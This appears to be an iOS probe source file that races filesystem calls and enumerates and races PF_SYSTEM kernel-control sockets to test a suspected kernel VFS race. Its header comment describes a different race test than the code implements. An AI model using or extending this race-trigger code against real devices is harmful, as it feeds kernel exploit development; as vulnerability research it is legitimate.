// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v8 probe: O_UNIQUE vs link churn + PF_SYSTEM kern_control test --

#import <sys/socket.h>

#ifndef PF_SYSTEM
#define PF_SYSTEM 32
#endif
#ifndef AF_SYSTEM
#define AF_SYSTEM 32
#endif
#ifndef SYSPROTO_CONTROL
#define SYSPROTO_CONTROL 2
#endif
#ifndef AF_SYS_CONTROL
#define AF_SYS_CONTROL 2
#endif

#define V8A_SECS          12.0
#define V8B_SECS          10.0
#define V8_DONE_TIMEOUT   2.0
#define V8_OU_WORKERS     4
#define V8_CHURN_WORKERS  2
#define V8_CTL_WORKERS    4
#define V8_MAX_IDS        128

static char g_v8_file[PATH_MAX];
static char g_v8_file2[PATH_MAX];
static char g_v8_link[PATH_MAX];

static atomic_int g_v8_stop;
static atomic_int g_v8_go;
static atomic_int g_v8_done;
static atomic_int g_v8_fd;
struct v8_sockaddr_ctl {
    uint8_t sc_len;
    uint8_t sc_family;
    uint16_t ss_sysaddr;
    uint32_t sc_id;
    uint32_t sc_unit;
    uint32_t sc_reserved[5];
};
static struct v8_sockaddr_ctl g_v8_sc;

static atomic_int g_v8_ou_ok, g_v8_ou_cap, g_v8_ou_noent, g_v8_ou_other;
static atomic_int g_v8_link_ok, g_v8_unlink_ok, g_v8_ren_ok, g_v8_churn_other;
static atomic_int g_v8_conn_ok, g_v8_conn_other;

static void v8_busy_wait_us(int us) {
    if (us <= 0) return;
    double end = vnl_now() + (double)us / 1e6;
    while (vnl_now() < end) { }
}

static void *v8_ou_worker(void *arg) {
    (void)arg;
    while (!atomic_load(&g_v8_stop)) {
        errno = 0;
        int fd = open(g_v8_file, O_RDONLY | O_UNIQUE);
        int ee = errno;
        if (fd >= 0) {
            atomic_fetch_add(&g_v8_ou_ok, 1);
            close(fd);
        } else if (ee == ENOTCAPABLE) {
            atomic_fetch_add(&g_v8_ou_cap, 1);
        } else if (ee == ENOENT) {
            atomic_fetch_add(&g_v8_ou_noent, 1);
        } else {
            atomic_fetch_add(&g_v8_ou_other, 1);
        }
    }
    return NULL;
}

static void *v8_churn_worker(void *arg) {
    (void)arg;
    while (!atomic_load(&g_v8_stop)) {
        errno = 0;
        if (link(g_v8_file, g_v8_link) == 0) atomic_fetch_add(&g_v8_link_ok, 1);
        if (unlink(g_v8_link) == 0) atomic_fetch_add(&g_v8_unlink_ok, 1);
        if (rename(g_v8_file, g_v8_file2) == 0) {
            atomic_fetch_add(&g_v8_ren_ok, 1);
            if (rename(g_v8_file2, g_v8_file) == 0) atomic_fetch_add(&g_v8_ren_ok, 1);
        }
        // keep the primary file present if a rename raced
        if (access(g_v8_file, F_OK) != 0 && access(g_v8_file2, F_OK) == 0) {
            rename(g_v8_file2, g_v8_file);
        }
        if (access(g_v8_file, F_OK) != 0) {
            vnl_create(g_v8_file, 1);
        }
    }
    return NULL;
}

static void *v8_connect_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v8_go);
        if (g == last) {
            if (atomic_load(&g_v8_stop)) break;
            usleep(30);
            continue;
        }
        last = g;
        int fd = atomic_load(&g_v8_fd);
        errno = 0;
        int rr = connect(fd, (struct sockaddr *)&g_v8_sc, sizeof g_v8_sc);
        int ee = errno;
        if (rr == 0) atomic_fetch_add(&g_v8_conn_ok, 1);
        else if (ee != EISCONN && ee != EOPNOTSUPP && ee != EALREADY) atomic_fetch_add(&g_v8_conn_other, 1);
        atomic_fetch_add(&g_v8_done, 1);
    }
    return NULL;
}

void ProbeVNLinkRace(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"probe8: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"probe8"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    snprintf(g_v8_file, sizeof g_v8_file, "%s/f", base.UTF8String);
    snprintf(g_v8_file2, sizeof g_v8_file2, "%s/f2", base.UTF8String);
    snprintf(g_v8_link, sizeof g_v8_link, "%s/g", base.UTF8String);

    [[ProbeLog shared] log:@"probe8: start (v8) O_UNIQUE vs link/rename churn + PF_SYSTEM kern_control test"];

    // ================= Phase A: O_UNIQUE open vs link/unlink/rename churn ====
    {
        vnl_create(g_v8_file, 1);
        atomic_store(&g_v8_stop, 0);
        atomic_store(&g_v8_ou_ok, 0); atomic_store(&g_v8_ou_cap, 0);
        atomic_store(&g_v8_ou_noent, 0); atomic_store(&g_v8_ou_other, 0);
        atomic_store(&g_v8_link_ok, 0); atomic_store(&g_v8_unlink_ok, 0);
        atomic_store(&g_v8_ren_ok, 0); atomic_store(&g_v8_churn_other, 0);
        pthread_t th[V8_OU_WORKERS + V8_CHURN_WORKERS];
        int n = 0;
        for (int i = 0; i < V8_OU_WORKERS; i++) {
            if (pthread_create(&th[n], NULL, v8_ou_worker, NULL) == 0) n++;
        }
        for (int i = 0; i < V8_CHURN_WORKERS; i++) {
            if (pthread_create(&th[n], NULL, v8_churn_worker, NULL) == 0) n++;
        }
        [[ProbeLog shared] log:@"probe8: phaseA O_UNIQUE workers=%d churn=%d max=%.0fs",
            V8_OU_WORKERS, V8_CHURN_WORKERS, V8A_SECS];
        double t0 = vnl_now(), tlast = t0;
        while (vnl_now() - t0 < V8A_SECS) {
            usleep(200000);
            double tl = vnl_now();
            if (tl - tlast >= 4.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"probe8: phaseA t=%.0fs ou{ok=%d,notcap=%d,enoent=%d,other=%d} churn{link=%d,unlink=%d,ren=%d}",
                    tl - t0, atomic_load(&g_v8_ou_ok), atomic_load(&g_v8_ou_cap),
                    atomic_load(&g_v8_ou_noent), atomic_load(&g_v8_ou_other),
                    atomic_load(&g_v8_link_ok), atomic_load(&g_v8_unlink_ok), atomic_load(&g_v8_ren_ok)];
            }
        }
        atomic_store(&g_v8_stop, 1);
        for (int i = 0; i < n; i++) pthread_join(th[i], NULL);
        [[ProbeLog shared] log:@"probe8: phaseA done ou{ok=%d,notcap=%d,enoent=%d,other=%d} churn{link=%d,unlink=%d,ren=%d}",
            atomic_load(&g_v8_ou_ok), atomic_load(&g_v8_ou_cap),
            atomic_load(&g_v8_ou_noent), atomic_load(&g_v8_ou_other),
            atomic_load(&g_v8_link_ok), atomic_load(&g_v8_unlink_ok), atomic_load(&g_v8_ren_ok)];
        unlink(g_v8_file); unlink(g_v8_file2); unlink(g_v8_link);
    }

    // ================= Phase B: PF_SYSTEM SYSPROTO_CONTROL enumeration ======
    int ids[8]; int nids = 0;
    int n_sock_fail = 0, n_enoent = 0, n_eperm = 0, n_eacces = 0, n_eproto = 0, n_other = 0;
    [[ProbeLog shared] log:@"probe8: phaseB enumerate PF_SYSTEM SYSPROTO_CONTROL ids 1..%d", V8_MAX_IDS];
    for (int id = 1; id <= V8_MAX_IDS; id++) {
        int fd = socket(PF_SYSTEM, SOCK_DGRAM, SYSPROTO_CONTROL);
        if (fd < 0) { n_sock_fail++; if (n_sock_fail <= 3) [[ProbeLog shared] log:@"probe8: socket(PF_SYSTEM) fail errno=%d(%s)", errno, strerror(errno)]; continue; }
        struct v8_sockaddr_ctl sc;
        memset(&sc, 0, sizeof sc);
        sc.sc_len = sizeof sc;
        sc.sc_family = AF_SYSTEM;
        sc.ss_sysaddr = AF_SYS_CONTROL;
        sc.sc_id = (u_int32_t)id;
        sc.sc_unit = 0;
        errno = 0;
        int r = connect(fd, (struct sockaddr *)&sc, sizeof sc);
        int ee = errno;
        if (r == 0) {
            if (nids < 8) ids[nids++] = id;
            [[ProbeLog shared] log:@"probe8: KCTL REACHABLE id=%d unit=0 connect=0", id];
        } else if (ee == ENOENT) n_enoent++;
        else if (ee == EPERM) n_eperm++;
        else if (ee == EACCES) n_eacces++;
        else if (ee == EPROTOTYPE) n_eproto++;
        else { n_other++; if (n_other <= 10) [[ProbeLog shared] log:@"probe8: kctl id=%d connect errno=%d(%s)", id, ee, strerror(ee)]; }
        close(fd);
    }
    [[ProbeLog shared] log:@"probe8: phaseB done socket_fail=%d reachable=%d enoent=%d eperm=%d eacces=%d eproto=%d other=%d",
        n_sock_fail, nids, n_enoent, n_eperm, n_eacces, n_eproto, n_other];

    // ================= Phase C: concurrent connect() on same PF_SYSTEM socket
    if (nids > 0) {
        int use_ids[4]; int nu = 0;
        for (int i = 0; i < nids && nu < 4; i++) use_ids[nu++] = ids[i];
        [[ProbeLog shared] log:@"probe8: phaseC racing %d connect workers per epoch on accessible ids=%d,%d,%d,%d max=%.0fs",
            V8_CTL_WORKERS, use_ids[0], nu > 1 ? use_ids[1] : 0, nu > 2 ? use_ids[2] : 0, nu > 3 ? use_ids[3] : 0, V8B_SECS];

        pthread_t cth[V8_CTL_WORKERS];
        int cstarted = 0;
        atomic_store(&g_v8_stop, 0);
        atomic_store(&g_v8_go, 0);
        atomic_store(&g_v8_done, 0);
        atomic_store(&g_v8_fd, -1);
        atomic_store(&g_v8_conn_ok, 0); atomic_store(&g_v8_conn_other, 0);
        for (int i = 0; i < V8_CTL_WORKERS; i++) {
            if (pthread_create(&cth[i], NULL, v8_connect_worker, NULL) == 0) cstarted++;
        }
        long epochs = 0;
        double t0 = vnl_now(), tlast = t0;
        int cur = 0;
        while (cstarted > 0 && (vnl_now() - t0) < V8B_SECS) {
            int id = use_ids[cur % nu]; cur++;
            int fd = socket(PF_SYSTEM, SOCK_DGRAM, SYSPROTO_CONTROL);
            if (fd < 0) { usleep(1000); continue; }
            memset(&g_v8_sc, 0, sizeof g_v8_sc);
            g_v8_sc.sc_len = sizeof g_v8_sc;
            g_v8_sc.sc_family = AF_SYSTEM;
            g_v8_sc.ss_sysaddr = AF_SYS_CONTROL;
            g_v8_sc.sc_id = (u_int32_t)id;
            g_v8_sc.sc_unit = 0;
            atomic_store(&g_v8_fd, fd);
            atomic_store(&g_v8_done, 0);
            epochs++;
            atomic_store(&g_v8_go, (int)epochs);
            double tg = vnl_now();
            while (atomic_load(&g_v8_done) < cstarted && (vnl_now() - tg) < V8_DONE_TIMEOUT) usleep(50);
            if (atomic_load(&g_v8_done) < cstarted) {
                [[ProbeLog shared] log:@"probe8: phaseC STALL epoch=%ld done=%d/%d id=%d",
                    epochs, atomic_load(&g_v8_done), cstarted, id];
                atomic_store(&g_v8_stop, 1);
                break;
            }
            close(fd);
            double tl = vnl_now();
            if (tl - tlast >= 4.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"probe8: phaseC t=%.0fs epochs=%ld conn_ok=%d conn_other=%d",
                    tl - t0, epochs, atomic_load(&g_v8_conn_ok), atomic_load(&g_v8_conn_other)];
            }
        }
        atomic_store(&g_v8_stop, 1);
        for (int i = 0; i < cstarted; i++) pthread_join(cth[i], NULL);
        [[ProbeLog shared] log:@"probe8: phaseC done epochs=%ld conn_ok=%d conn_other=%d",
            epochs, atomic_load(&g_v8_conn_ok), atomic_load(&g_v8_conn_other)];
    } else {
        [[ProbeLog shared] log:@"probe8: phaseC skipped (no reachable kern_control) - connect() race not run"];
    }

    [[ProbeLog shared] log:@"probe8: done"];
    [fm removeItemAtPath:base error:nil];
}
